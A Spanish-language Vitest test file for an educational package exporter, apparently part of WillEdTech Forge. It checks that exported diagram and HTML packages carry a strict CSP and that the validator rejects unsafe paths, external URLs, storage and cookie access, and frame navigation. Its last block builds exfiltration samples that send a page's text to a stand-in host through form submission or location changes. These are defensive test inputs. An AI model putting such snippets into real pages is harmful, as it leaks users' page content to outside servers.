import { describe, expect, it } from 'vitest';
import { buildDiagramPackage } from '../src/server/package/diagram.js';
import { PACKAGE_CSP, Manifest, type PackageFiles } from '../src/server/package/manifest.js';
import { MAX_PACKAGE_BYTES, validatePackage } from '../src/server/package/validate.js';
import { buildHtmlPackage } from '../src/server/package/html.js';
import { LEGACY_PACKAGE_CSPS } from '../src/shared/package.js';
import { PLANTILLAS } from '../src/shared/templates/index.js';
import { makePng } from './helpers/png.js';

const base = {
  id: 'pendulo', titulo: 'Péndulo <simple>', descripcion: 'Diagrama "del" péndulo & sus fuerzas', version: 2,
  claro: makePng(4, 3), oscuro: makePng(5, 2), exportado: '2026-12-17T15:00:00.000Z',
};
const build = () => buildDiagramPackage(base);

/** Copia del paquete con cambios; `null` borra el archivo. */
function withFiles(files: PackageFiles, changes: Record<string, string | Buffer | null>): PackageFiles {
  const out = new Map(files);
  for (const [k, v] of Object.entries(changes)) {
    if (v === null) out.delete(k); else out.set(k, Buffer.isBuffer(v) ? v : Buffer.from(v));
  }
  return out;
}
const html = (files: PackageFiles) => files.get('index.html')!.toString('utf8');
const manifestOf = (files: PackageFiles) => JSON.parse(files.get('forge.json')!.toString('utf8'));
const errorsOf = (files: PackageFiles) => {
  const r = validatePackage(files);
  expect(r.ok).toBe(false);
  return r.ok ? [] : r.errores;
};

describe('buildDiagramPackage', () => {
  it('produce forge.json e index.html válidos', async () => {
    const files = await build();
    expect([...files.keys()].sort()).toEqual(['forge.json', 'index.html']);
    const r = validatePackage(files);
    expect(r).toMatchObject({ ok: true, manifest: { contrato: 'forge-paquete-v1', id: 'pendulo', tipo: 'diagrama', version: 2, entrada: 'index.html' } });
    const m = manifestOf(files);
    expect(Manifest.parse(m)).toBeTruthy();
    expect(m.requisitos).toEqual({ red: false, almacenamiento: false, sandbox: 'allow-scripts allow-forms' });
    expect(m.origen).toEqual({ aplicacion: 'WillEdTech Forge', proyecto: 'pendulo', exportado: '2026-12-17T15:00:00.000Z' });
    expect(m.titulo).toBe('Péndulo <simple>');
  });

  it('index.html: CSP, dos imágenes incrustadas, modo oscuro, alt escapado y sin scripts', async () => {
    const h = html(await build());
    expect(PACKAGE_CSP).toBe(
      "default-src 'self' 'unsafe-inline' data: blob:; connect-src 'none'; form-action 'none'; base-uri 'none'; object-src 'none'; frame-src 'none'",
    );
    expect(h).toContain(`<meta http-equiv="Content-Security-Policy" content="${PACKAGE_CSP}">`);
    expect(h.match(/data:image\/png;base64,/g)).toHaveLength(2);
    expect(h).toContain('prefers-color-scheme: dark');
    expect(h).toContain('alt="Diagrama &quot;del&quot; péndulo &amp; sus fuerzas"');
    expect(h).toContain('<title>Péndulo &lt;simple&gt;</title>');
    expect(h).not.toMatch(/<script/i);
    expect(h).toContain('object-fit: contain');
    expect(h).not.toMatch(/forge/i);
  });

  it('rechaza un PNG inválido', async () => {
    await expect(buildDiagramPackage({ ...base, claro: Buffer.from('no es png') })).rejects.toThrow(/png/i);
    await expect(buildDiagramPackage({ ...base, oscuro: Buffer.alloc(0) })).rejects.toThrow(/png/i);
  });

  it('rechaza un id o una versión inválidos', async () => {
    await expect(buildDiagramPackage({ ...base, id: '../x' })).rejects.toThrow();
    await expect(buildDiagramPackage({ ...base, version: 0 })).rejects.toThrow();
  });
});

describe('validatePackage rechaza y nombra la causa', () => {
  it('falta forge.json', async () => {
    expect(errorsOf(withFiles(await build(), { 'forge.json': null })).join()).toMatch(/forge\.json/);
  });
  it('forge.json que no es JSON', async () => {
    expect(errorsOf(withFiles(await build(), { 'forge.json': '{' })).join()).toMatch(/forge\.json/);
  });
  it('contrato distinto', async () => {
    const files = await build();
    const m = { ...manifestOf(files), contrato: 'forge-paquete-v0' };
    expect(errorsOf(withFiles(files, { 'forge.json': JSON.stringify(m) })).join()).toMatch(/contrato/);
  });
  it('requisitos.red = true', async () => {
    const files = await build();
    const m = manifestOf(files); m.requisitos.red = true;
    expect(errorsOf(withFiles(files, { 'forge.json': JSON.stringify(m) })).join()).toMatch(/requisitos/);
  });
  it('entrada inexistente', async () => {
    const files = await build();
    const m = { ...manifestOf(files), entrada: 'otra.html' };
    expect(errorsOf(withFiles(files, { 'forge.json': JSON.stringify(m) })).join()).toMatch(/entrada/);
  });
  it.each(['../fuera.txt', '/abs.txt', 'a/../../b.txt', 'C:/x.txt', 'a\\b.txt', 'a//b.txt', ''])('ruta insegura %j', async (ruta) => {
    expect(errorsOf(withFiles(await build(), { [ruta]: 'x' })).join()).toMatch(/ruta/i);
  });
  it.each([
    '<img src="https://x/a.png">', "<script src='http://x/a.js'></script>", '<a href="//x">x</a>',
    '<style>body{background:url(http://x/a.png)}</style>', '<style>@import "https://x/a.css";</style>',
    '<img srcset="https://x/a.png 1x">', '<form action="https://x"></form>',
  ])('URL externa %s', async (frag) => {
    const files = await build();
    expect(errorsOf(withFiles(files, { 'index.html': html(files).replace('</body>', `${frag}</body>`) })).join()).toMatch(/externa/);
  });
  it('URL externa en un .js o .css propio', async () => {
    const files = withFiles(await build(), { 'app.css': 'a{background:url("https://x")}', 'app.js': 'import x from "https://x/m.js"' });
    const errs = errorsOf(files).join('\n');
    expect(errs).toMatch(/app\.css/);
    expect(errs).toMatch(/app\.js/);
  });
  it.each(['localStorage', 'sessionStorage', 'indexedDB', 'document.cookie', 'window.parent', 'window.top', 'window.open('])('usa %s', async (api) => {
    const files = await build();
    const errs = errorsOf(withFiles(files, { 'index.html': html(files).replace('</body>', `<script>${api}</script></body>`) }));
    expect(errs.join()).toContain(api.replace('(', ''));
  });
  it('index.html sin la CSP', async () => {
    const files = await build();
    expect(errorsOf(withFiles(files, { 'index.html': html(files).replace(/<meta http-equiv[^>]+>/, '') })).join()).toMatch(/CSP/);
  });
  it.each([
    '<meta http-equiv="refresh" content="0;url=https://x/">',
    "<meta http-equiv='Refresh' content='0; URL=//x'>",
    '<meta content="0;url=https://x" http-equiv=refresh>',
    '<meta http-equiv="set-cookie" content="a=b">',
  ])('http-equiv distinto de la CSP %s', async (frag) => {
    const files = await build();
    expect(errorsOf(withFiles(files, { 'index.html': html(files).replace('</head>', `${frag}</head>`) })).join()).toMatch(/http-equiv/);
  });
  it('el paquete generado (solo la CSP) sigue siendo válido', async () => {
    expect(validatePackage(await build()).ok).toBe(true);
  });
  it('total mayor que 20 MB', async () => {
    expect(MAX_PACKAGE_BYTES).toBe(20 * 1024 * 1024);
    expect(errorsOf(withFiles(await build(), { 'grande.bin': Buffer.alloc(MAX_PACKAGE_BYTES) })).join()).toMatch(/20 MB/);
  });
});

describe('buildHtmlPackage (hito 2)', () => {
  const htmlBase = { id: 'quiz', titulo: 'Quiz', descripcion: 'Preguntas de repaso', version: 1, tipo: 'interactivo' as const, exportado: '2026-12-18T10:00:00.000Z' };

  it('la plantilla de preguntas pasa el validador como interactivo', () => {
    const files = buildHtmlPackage({ ...htmlBase, html: PLANTILLAS.preguntas!.generar(PLANTILLAS.preguntas!.defecto) });
    expect(validatePackage(files)).toMatchObject({ ok: true, manifest: { tipo: 'interactivo' } });
    expect(manifestOf(files).tipo).toBe('interactivo');
  });

  it('la plantilla del péndulo pasa el validador como simulación', () => {
    const files = buildHtmlPackage({ ...htmlBase, tipo: 'simulacion', html: PLANTILLAS.pendulo!.generar(PLANTILLAS.pendulo!.defecto) });
    expect(validatePackage(files)).toMatchObject({ ok: true, manifest: { tipo: 'simulacion' } });
  });

  it('un HTML sin <head> ni CSP termina con la CSP y pasa', () => {
    const files = buildHtmlPackage({ ...htmlBase, html: '<!doctype html><p>Hola</p>' });
    expect(html(files)).toBe(`<!doctype html>\n<meta http-equiv="Content-Security-Policy" content="${PACKAGE_CSP}">\n<p>Hola</p>`);
    expect(validatePackage(files).ok).toBe(true);
    expect(html(buildHtmlPackage({ ...htmlBase, html: '<p>x</p>' })).startsWith('<meta http-equiv="Content-Security-Policy"')).toBe(true);
  });

  it('con <head> la CSP va justo después', () => {
    const files = buildHtmlPackage({ ...htmlBase, html: '<html><head lang="es"><title>t</title></head><body>x</body></html>' });
    expect(html(files)).toContain(`<head lang="es">\n<meta http-equiv="Content-Security-Policy" content="${PACKAGE_CSP}"><title>`);
    expect(validatePackage(files).ok).toBe(true);
  });

  it('otra CSP no se reemplaza: la rechaza el validador', () => {
    const files = buildHtmlPackage({ ...htmlBase, html: `<head><meta http-equiv="Content-Security-Policy" content="default-src *"></head>` });
    expect(errorsOf(files).join()).toMatch(/CSP/);
  });

  it('<script src> de un CDN → rechazado con la URL en el mensaje', () => {
    const files = buildHtmlPackage({ ...htmlBase, html: '<p>x</p><script src="https://cdn.example/x.js"></script>' });
    expect(errorsOf(files).some((e) => e.includes('https://cdn.example/x.js'))).toBe(true);
  });

  it('fetch() dinámico no lo detecta el validador: lo bloquea la CSP (connect-src none), que sale intacta', () => {
    const files = buildHtmlPackage({ ...htmlBase, html: "<script>fetch('https://x')</script>" });
    expect(validatePackage(files).ok).toBe(true);
    expect(html(files)).toContain(`content="${PACKAGE_CSP}"`);
    expect(PACKAGE_CSP).toContain("connect-src 'none'");
  });
});

describe('aislamiento de red: evasiones con URL armada en JS', () => {
  const htmlBase2 = { id: 'r', titulo: 'R', descripcion: 'Recurso', version: 1, tipo: 'interactivo' as const, exportado: '2026-12-18T00:00:00.000Z' };
  const pkg = (code: string) => buildHtmlPackage({ ...htmlBase2, html: `<p>x</p><script>${code}</script>` });
  const URL_ARMADA = `var u = "https:" + "//servidor.example/?d=" + encodeURIComponent(document.body.innerText);`;

  it('form.submit() con action armada: el validador no la ve, la frena form-action none de la CSP exportada', () => {
    const files = pkg(`${URL_ARMADA} var f = document.createElement("form"); f.action = u; document.body.append(f); f.submit();`);
    expect(validatePackage(files).ok).toBe(true);
    expect(html(files)).toContain(`content="${PACKAGE_CSP}"`);
    for (const d of ["form-action 'none'", "base-uri 'none'", "object-src 'none'", "frame-src 'none'", "connect-src 'none'"]) {
      expect(PACKAGE_CSP).toContain(d);
    }
  });

  it.each([
    'location = u;',
    'location.href = u;',
    'window.location = u;',
    'window.location.href=u;',
    'self.location.assign(u);',
    'document.location.replace(u);',
    'location.search = "?d=1";',
    'globalThis.location.host = "servidor.example";',
  ])('navegar el marco con %s → rechazado', (nav) => {
    expect(errorsOf(pkg(`${URL_ARMADA} ${nav}`)).join()).toMatch(/cambia location/);
  });

  it.each([
    'if (location.href === "x") {}',
    'location.hash = "#paso-2";',
    'var q = location.search;',
    'var datos = { location: "Bogotá" }; datos.location = "Cali";',
    'const location = "aula";',
  ])('%s no se toma como navegación', (code) => {
    expect(validatePackage(pkg(code)).ok).toBe(true);
  });

  it('WebRTC (no pasa por connect-src) → rechazado', () => {
    expect(errorsOf(pkg('new RTCPeerConnection({ iceServers: [] });')).join()).toMatch(/RTCPeerConnection/);
  });

  it('código guardado con la CSP anterior se actualiza al exportar y pasa', () => {
    const viejo = `<head><meta http-equiv="Content-Security-Policy" content="${LEGACY_PACKAGE_CSPS[0]}"></head><body>x</body>`;
    const files = buildHtmlPackage({ ...htmlBase2, html: viejo });
    expect(html(files)).toContain(`content="${PACKAGE_CSP}"`);
    expect(html(files)).not.toContain(`content="${LEGACY_PACKAGE_CSPS[0]}"`);
    expect(validatePackage(files).ok).toBe(true);
  });
});
